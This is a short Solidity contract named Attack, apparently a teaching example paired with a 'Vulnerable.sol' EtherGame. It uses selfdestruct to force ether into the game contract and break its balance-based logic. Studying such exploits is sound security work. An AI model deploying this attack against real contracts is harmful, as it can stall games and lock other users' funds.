// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable.sol";

contract Attack {
    EtherGame etherGame;
    constructor(EtherGame _etherGame) {
        etherGame = EtherGame(_etherGame);
    }
    function attack() public payable {

        address payable addr = payable(address(etherGame));
        selfdestruct(addr);
    }
}
